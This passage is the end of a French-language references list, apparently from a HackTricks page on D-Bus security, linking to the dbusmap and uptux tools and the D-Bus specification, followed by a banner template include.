- [5] [taviso/dbusmap — « Nmap pour D-Bus »](https://github.com/taviso/dbusmap)
- [6] [initstring/uptux](https://github.com/initstring/uptux)
- [7] [dbus.freedesktop.org - documentation de D-Bus](http://dbus.freedesktop.org/doc/dbus-specification.html)

{{#include ../../banners/hacktricks-training.md}}
